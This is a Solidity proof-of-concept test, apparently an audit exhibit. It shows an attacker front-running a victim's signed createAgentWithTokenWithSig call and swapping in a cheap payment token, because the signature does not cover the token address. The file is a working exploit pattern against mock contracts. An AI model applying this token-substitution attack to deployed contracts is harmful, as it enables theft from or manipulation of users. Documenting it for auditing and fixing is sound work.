// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_558_L10b1_r2 is ExhibitHarness {
    MockERC20 internal cheapToken;
    address internal victim;
    address internal attacker = address(0xBEEF);

    function _setup() private {
        cheapToken = new MockERC20();
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addPaymentAddress(address(cheapToken));
        blueprint.setCreateAgentTokenCost(address(cheapToken), 1e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);

        _setup();

        (bytes memory sig, address signer) = generateSignature(projectId, "base64Proposal", "serverURL");
        victim = signer;

        mockToken.mint(victim, 1000e18);
        cheapToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        cheapToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(cheapToken));

        uint256 cheapBefore = cheapToken.balanceOf(victim);
        uint256 intendedBefore = mockToken.balanceOf(victim);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId, "base64Proposal", address(0), "serverURL", address(cheapToken), sig
        );

        uint256 cheapAfter = cheapToken.balanceOf(victim);
        uint256 intendedAfter = mockToken.balanceOf(victim);

        // Victim was charged the attacker-substituted dust token instead of the intended one.
        assertEq(cheapBefore - cheapAfter, 1e18, "victim charged substituted dust token");
        assertEq(intendedBefore - intendedAfter, 0, "intended token should not be charged");
        assertTrue(requestID != bytes32(0), "agent request not created");

        _impact("victim_loss", 1e18);
        _impact("intended_cost_avoided", 100e18);
    }
}

